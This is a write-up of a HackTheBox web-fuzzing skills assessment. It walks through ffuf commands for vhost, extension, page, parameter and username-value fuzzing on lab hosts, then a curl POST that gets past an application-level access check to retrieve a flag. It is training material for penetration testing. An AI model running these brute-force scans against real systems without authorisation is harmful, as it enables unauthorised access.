# Web Fuzzing — Skills Assessment (HTB) — Writeup

> **Type:** HTB Skill Assessment
> **Category:** Web
> **Difficulty:** Easy
> **Date:** [2026-07-16]


---

## TL;DR

Starting from a bare IP with no domain information, subdomain/vhost fuzzing against `*.academy.htb` revealed three subdomains (`archive`, `faculty`, `test`). Extension fuzzing on the discovered pages showed the backend accepted `.php`, `.phps`, and `.php7`. Directory/page enumeration on the `faculty` vhost surfaced a restricted page (`courses/linux-security.php7`) returning "You don't have access!". Parameter fuzzing (GET and POST) against that page identified hidden parameters, and fuzzing one of them (`username`) with a wordlist returned a valid value that unlocked page content containing the flag.

---
## Table of Contents
- [Summary](#summary)
- [Scope / Target Info](#scope--target-info)
- [Enumeration](#enumeration)
- [Flags / Root Cause](#flags--root-cause)
- [Lessons Learned](#lessons-learned)
- [References](#references)

---

## Summary

The assessment simulated the first phase of a penetration test against an online academy site, given only an IP address. The task chain was: (1) discover subdomains/vhosts via fuzzing, (2) discover accepted file extensions, (3) enumerate pages to find an access-restricted resource, (4) fuzz that resource for hidden parameters, (5) fuzz the parameter values to bypass the restriction and retrieve a flag.

## Scope / Target Info

| Item | Value |
|---|---|
| Target IP | `<ip-address>` |
| Target Port | `<port>` 
| Base domain | `academy.htb` |
| Discovered vhosts | `archive.academy.htb`, `faculty.academy.htb`, `test.academy.htb` |
| Backend | PHP (extensions `.php`, `.phps`, `.php7`) |


---
<br>

> **Note:** Don't Forget to add your `<ip-address>` with the domain `academy.htb` in `/etc/hosts` and the subdomains you found.
```
echo "<ip-address>  academy.htb" >> /etc/hosts
```

## Enumeration

### Step 1 — Subdomain / VHost fuzzing

Since only an IP was given, subdomains were discovered by fuzzing the `Host` header against the base domain `academy.htb`:

```bash
ffuf -w /opt/useful/seclists/Discovery/DNS/subdomains-top1million-110000.txt:FUZZ \
     -u http://academy.htb:PORT/ \
     -H 'Host: FUZZ.academy.htb' \
     -ic -fs xxx
```

**Flags used:**
- `-w` — wordlist for the `FUZZ` keyword
- `-ic` — ignore comments in the wordlist (strips SecLists license header lines)
- `-fs 985` — filters out responses of size 

**Result — discovered subdomains:**
```
✅ archive
✅ faculty
✅ test
```

### Step 2 — Extension fuzzing

Before enumerating pages, the accepted server-side script extensions were identified:

```bash
ffuf -w /opt/useful/seclists/Discovery/Web-Content/web-extensions-big.txt:FUZZ \
     -u http://academy.htb:PORT/indexFUZZ \
     -ic -fs 279
```

**Result — accepted extensions:**
```
.php
.phps
.php7
```

### Step 3 — Page/directory enumeration per vhost

Enumerating pages across the discovered vhosts (using the extensions above) surfaced a restricted resource:

**Identified pages:**
```
http://archive.academy.htb:PORT/courses/
http://archive.academy.htb:PORT/courses/index.php
http://faculty.academy.htb:PORT/courses/linux-security.php7  → "You don't have access!"
```

**Restricted page URL (answer to objective 3):**
```
http://faculty.academy.htb:PORT/courses/linux-security.php7
```


### Step 4 — Parameter discovery on the restricted page

Both GET and POST parameter fuzzing were run against the restricted page:

```bash
# GET method
ffuf -w /opt/useful/seclists/Discovery/Web-Content/burp-parameter-names.txt:FUZZ \
     -u http://faculty.academy.htb:PORT/courses/linux-security.php7?FUZZ=key \
     -ic -fs xxx
```

```bash
# POST method
ffuf -w /opt/useful/seclists/Discovery/Web-Content/burp-parameter-names.txt:FUZZ \
     -u http://faculty.academy.htb:PORT/courses/linux-security.php7 \
     -X POST -d 'FUZZ=key' \
     -H 'Content-Type: application/x-www-form-urlencoded' \
     -ic -fs 781
```

**Result:**  found : `username`, `user`

### Step 5 — Value fuzzing to bypass access control

With `username` identified as an accepted parameter, its value was fuzzed against a large username wordlist:

```bash
ffuf -w /opt/useful/seclists/Usernames/xato-net-10-million-usernames.txt:FUZZ \
     -u http://faculty.academy.htb:PORT/courses/linux-security.php7 \
     -X POST -d 'username=FUZZ' \
     -H 'Content-Type: application/x-www-form-urlencoded' \
     -ic -fs 781
```

Response size filtering (`-fs 781`, the "no access" response size) isolated the value(s) that returned a different response — indicating successful bypass.

Confirmed manually with `curl`:

```bash
curl http://faculty.academy.htb:PORT/courses/linux-security.php7 \
     -X POST -d 'username=harry' \
     -H 'Content-Type: application/x-www-form-urlencoded' \
     | grep -E "HTB|flag"
```

`-E` in `grep` enables matching either `HTB` or `flag` as alternate patterns in the response body.


## Flags / Root Cause

- **Flag:** `HTB{...}` 
- **Core takeaway:** Full attack chain from zero information (bare IP) → vhost discovery → extension discovery → page discovery → parameter discovery → parameter value bruteforce → access-control bypass, entirely via `ffuf`-driven fuzzing at each stage.

## Lessons Learned

- When given only an IP with a virtual-hosted setup, `Host` header fuzzing is the correct first move before any URL path fuzzing makes sense.
- Extension discovery should precede page/content fuzzing — otherwise you miss the correct file suffix and every subsequent fuzz returns false negatives.
- A page that says "you don't have access" (rather than 403/401) is often doing an *application-level* check on a parameter rather than real authentication — a strong signal to pivot straight to parameter fuzzing.
- Response-size filtering (`-fs`) is the key lever throughout `ffuf`-based recon; identifying the "boring"/default response size early makes every later fuzz much faster to filter.

## References

- [ffuf GitHub — usage and filtering options](https://github.com/ffuf/ffuf)
- [SecLists — subdomains-top1million-110000.txt](https://github.com/danielmiessler/SecLists/tree/master/Discovery/DNS)
- [SecLists — web-extensions-big.txt](https://github.com/danielmiessler/SecLists/tree/master/Discovery/Web-Content)
- [SecLists — burp-parameter-names.txt](https://github.com/danielmiessler/SecLists/tree/master/Discovery/Web-Content)
- [PortSwigger — Access control vulnerabilities](https://portswigger.net/web-security/access-control)

---
